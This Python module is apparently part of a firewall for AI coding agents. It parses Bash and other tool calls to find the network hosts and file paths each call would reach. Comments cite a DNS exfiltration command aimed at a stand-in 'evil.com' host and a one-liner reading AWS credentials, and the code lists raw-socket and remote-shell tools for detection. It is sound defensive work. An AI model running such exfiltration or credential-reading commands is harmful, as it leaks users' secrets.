"""What a tool call will connect to and touch, for the firewall.

Best effort for Bash: it parses the commands an agent commonly runs. Anything
it cannot see (a script that opens a socket on its own) is left to Claude
Code's sandbox, which the firewall can sync its rules into.
"""

from __future__ import annotations

import os
import re
import shlex
import subprocess
from typing import Optional
from urllib.parse import urlsplit

from guardians_of_the_token.firewall import Request

URL_RE = re.compile(r"""\b(?:https?|ftp|wss?|git|ssh)://[^\s'"`<>|;)]+""", re.IGNORECASE)
HOSTLIKE_RE = re.compile(r"^(?:[a-z0-9-]+\.)+[a-z]{2,}(?::\d+)?(?:/\S*)?$", re.IGNORECASE)
SCP_RE = re.compile(r"^(?:[^@\s/]+@)?([a-z0-9.-]+\.[a-z]{2,}|[a-z0-9-]+):", re.IGNORECASE)
# Paths written inside quoted code (python -c "open('~/.aws/credentials')").
HOST_TOKEN_RE = re.compile(r"^(?:[a-z0-9-]+\.)+[a-z]{2,}$|^localhost$|^\d{1,3}(?:\.\d{1,3}){3}$", re.IGNORECASE)
# dig $(cat x).leak.evil.com: the shell splits it, so look at the raw text too.
DNS_TEXT_RE = re.compile(r"(?:^|[;&|(`\s])(?:dig|nslookup|host|ping)\s+([^;&|\n]*)")
DNS_HOST_RE = re.compile(r"(?:[a-z0-9-]+\.)+[a-z]{2,}\b", re.IGNORECASE)
EMBEDDED_PATH_RE = re.compile(
    r"""(?:~|\$HOME|\$\{HOME\})/[^\s'"`;|&)<>]+|/(?:Users|home|etc|private|var|opt|Library|root)/[^\s'"`;|&)<>]+"""
)

SEPARATORS = {";", "&&", "||", "|", "&", "(", ")", "\n", "|&"}
WRAPPERS = {"sudo", "env", "nohup", "time", "command", "exec", "xargs", "nice", "timeout", "caffeinate"}

URL_COMMANDS = {
    "curl", "wget", "http", "https", "xh", "httpie", "aria2c", "fetch", "lynx", "w3m",
}
INTERPRETERS = {
    "python", "python3", "node", "deno", "bun", "ruby", "perl", "php", "osascript", "bash", "sh", "zsh",
}
PACKAGE_COMMANDS = {"pip", "pip3", "uv", "npm", "npx", "pnpm", "yarn", "cargo", "go", "gem", "brew", "pipx"}
REMOTE_SHELL = {"ssh", "scp", "sftp", "rsync", "mosh"}
RAW_SOCKET = {"nc", "ncat", "netcat", "telnet", "socat", "openssl"}
DNS_COMMANDS = {"dig", "nslookup", "host", "ping", "traceroute"}
GIT_NETWORK = {"clone", "fetch", "pull", "push", "ls-remote", "submodule"}

WRITE_COMMANDS = {
    "rm", "rmdir", "mv", "touch", "mkdir", "chmod", "chown", "ln", "truncate", "tee", "install", "unlink", "shred",
}
REDIRECT_WRITE = {">", ">>", "&>", "1>", "2>", ">|"}
REDIRECT_READ = {"<"}


def _tokens(command: str) -> list[str]:
    lexer = shlex.shlex(command, posix=True, punctuation_chars=";&|()<>")
    lexer.whitespace_split = True
    lexer.commenters = ""
    try:
        return list(lexer)
    except ValueError:
        return command.split()


def _segments(tokens: list[str]) -> list[list[str]]:
    segments: list[list[str]] = [[]]
    for token in tokens:
        if token in SEPARATORS:
            segments.append([])
        else:
            segments[-1].append(token)
    return [s for s in segments if s]


def _strip_wrappers(segment: list[str]) -> list[str]:
    i = 0
    while i < len(segment):
        token = segment[i]
        name = os.path.basename(token)
        if "=" in token and not token.startswith(("-", "/", ".")) and name == token:
            i += 1  # FOO=bar prefix
            continue
        if name in WRAPPERS:
            i += 1
            while i < len(segment) and segment[i].startswith("-"):
                i += 1
            continue
        break
    return segment[i:]


def _program(segment: list[str]) -> str:
    if not segment:
        return ""
    name = os.path.basename(segment[0])
    return re.sub(r"\d+(\.\d+)*$", "", name) if name.startswith("python") else name


def host_of(url: str) -> Optional[str]:
    try:
        parts = urlsplit(url if "://" in url else f"//{url}")
        return (parts.hostname or "").lower() or None
    except ValueError:
        return None


def _remote_url(cwd: str, remote: str) -> Optional[str]:
    try:
        out = subprocess.run(
            ["git", "-C", cwd or ".", "remote", "get-url", remote],
            capture_output=True, text=True, timeout=2,
        )
    except (OSError, subprocess.SubprocessError):
        return None
    return out.stdout.strip() or None if out.returncode == 0 else None


def _git_hosts(args: list[str], cwd: str) -> list[str]:
    # skip global flags like -C dir, -c k=v
    i = 0
    while i < len(args) and args[i].startswith("-"):
        i += 2 if args[i] in {"-C", "-c"} else 1
    if i >= len(args) or args[i] not in GIT_NETWORK:
        return []
    rest = [a for a in args[i + 1 :] if not a.startswith("-")]
    hosts = []
    for arg in rest:
        if "://" in arg:
            hosts.append(host_of(arg))
        elif SCP_RE.match(arg) and not os.path.exists(arg):
            hosts.append(SCP_RE.match(arg).group(1))
    if not hosts and args[i] != "clone":
        remote = rest[0] if rest else "origin"
        url = _remote_url(cwd, remote)
        if url:
            match = SCP_RE.match(url)
            hosts.append(host_of(url) if "://" in url else (match.group(1) if match else None))
    return [h for h in hosts if h]


def _hosts_in_segment(segment: list[str], cwd: str) -> list[str]:
    program = _program(segment)
    args = segment[1:]
    hosts: list[str] = []
    joined = " ".join(segment)
    if program in URL_COMMANDS | INTERPRETERS | PACKAGE_COMMANDS or program == "gh":
        hosts += [host_of(u) for u in URL_RE.findall(joined)]
    if program in URL_COMMANDS:
        for arg in args:
            if not arg.startswith("-") and "://" not in arg and HOSTLIKE_RE.match(arg):
                hosts.append(host_of(arg))
    elif program == "git":
        hosts += _git_hosts(args, cwd)
    elif program == "gh":
        hosts.append("github.com")
    elif program in REMOTE_SHELL:
        for arg in args:
            if arg.startswith("-"):
                continue
            match = SCP_RE.match(arg)
            if match:
                hosts.append(match.group(1))
            elif program in {"ssh", "mosh", "sftp"} and "@" in arg:
                hosts.append(arg.split("@", 1)[1])
            elif program in {"ssh", "mosh"} and HOSTLIKE_RE.match(arg):
                hosts.append(arg)
            if program in {"ssh", "mosh"} and hosts:
                break  # the rest is the remote command
    elif program in RAW_SOCKET | DNS_COMMANDS:
        for arg in args:
            if arg.startswith("-") or arg.startswith("@") or arg.isdigit():
                continue
            candidate = arg.rsplit(":", 1)[0] if program == "openssl" else arg.split(":", 1)[0]
            if program == "openssl" and ":" not in arg:
                continue
            if HOST_TOKEN_RE.match(candidate):
                hosts.append(candidate)
                if program != "openssl":
                    break
    return [h for h in (normalize(h) for h in hosts if h) if h]


def normalize(host: str) -> str:
    host = host.strip().strip("[]").lower().rstrip(".")
    return host


def _abs(path: str, cwd: str) -> str:
    path = path.replace("${HOME}", "~").replace("$HOME", "~")
    path = os.path.expanduser(path)
    if not os.path.isabs(path):
        path = os.path.join(cwd or os.getcwd(), path)
    try:
        return os.path.realpath(path)
    except OSError:
        return os.path.normpath(path)


def _looks_like_path(token: str) -> bool:
    if "://" in token or token.startswith("-"):
        return False
    return token.startswith(("/", "~", "$HOME", "${HOME}", "../")) or "/../" in token


def _files_in_segment(segment: list[str], raw: list[str], cwd: str) -> list[tuple[str, str]]:
    program = _program(segment)
    found: list[tuple[str, str]] = []
    write_all = program in WRITE_COMMANDS or (program == "sed" and any(a.startswith("-i") for a in segment))
    candidates = [t for t in segment[1:] if _looks_like_path(t)]
    for index, token in enumerate(candidates):
        access = "write" if write_all else "read"
        if program == "cp" and index == len(candidates) - 1 and len(candidates) > 1:
            access = "write"
        found.append((_abs(token, cwd), access))
    for i, token in enumerate(raw[:-1]):
        if token in REDIRECT_WRITE:
            found.append((_abs(raw[i + 1], cwd), "write"))
        elif token in REDIRECT_READ:
            found.append((_abs(raw[i + 1], cwd), "read"))
    return found


def bash_requests(command: str, cwd: str, project: str, agent: str = "claude") -> list[Request]:
    tokens = _tokens(command)
    requests: list[Request] = []
    raw_segments: list[list[str]] = [[]]
    for token in tokens:
        if token in SEPARATORS - {">", "<"}:
            raw_segments.append([])
        else:
            raw_segments[-1].append(token)
    for raw in raw_segments:
        if not raw:
            continue
        clean = []
        skip_next = False
        for i, token in enumerate(raw):
            if skip_next:
                skip_next = False
                continue
            if token in REDIRECT_WRITE | REDIRECT_READ:
                skip_next = True
                continue
            clean.append(token)
        segment = _strip_wrappers(clean)
        for host in _hosts_in_segment(segment, cwd):
            requests.append(Request("net", host, "connect", project, agent))
        for path, access in _files_in_segment(segment, raw, cwd):
            requests.append(Request("file", path, access, project, agent))
    for tail in DNS_TEXT_RE.findall(command):
        for host in DNS_HOST_RE.findall(tail):
            requests.append(Request("net", normalize(host), "connect", project, agent))
    for match in EMBEDDED_PATH_RE.findall(command):
        requests.append(Request("file", _abs(match.rstrip(".,"), cwd), "read", project, agent))
    return dedupe(requests)


def dedupe(requests: list[Request]) -> list[Request]:
    seen: dict[tuple[str, str], Request] = {}
    for req in requests:
        key = (req.kind, req.target)
        if key in seen:
            if req.access == "write":
                seen[key] = req  # write is the stricter check
            continue
        seen[key] = req
    return list(seen.values())


def tool_requests(tool_name: str, tool_input: dict, cwd: str, project: str, agent: str = "claude") -> list[Request]:
    """The firewall requests for one tool call."""
    if not isinstance(tool_input, dict):
        return []
    if tool_name == "Bash":
        return bash_requests(str(tool_input.get("command") or ""), cwd, project, agent)
    if tool_name == "WebFetch":
        host = host_of(str(tool_input.get("url") or ""))
        return [Request("net", host, "connect", project, agent)] if host else []
    if tool_name == "Read":
        path = tool_input.get("file_path")
        return [Request("file", _abs(path, cwd), "read", project, agent)] if path else []
    if tool_name in {"Edit", "Write", "MultiEdit"}:
        path = tool_input.get("file_path")
        return [Request("file", _abs(path, cwd), "write", project, agent)] if path else []
    if tool_name == "NotebookEdit":
        path = tool_input.get("notebook_path")
        return [Request("file", _abs(path, cwd), "write", project, agent)] if path else []
    if tool_name in {"Glob", "Grep"}:
        path = tool_input.get("path") or cwd
        return [Request("file", _abs(path, cwd), "read", project, agent)]
    return []
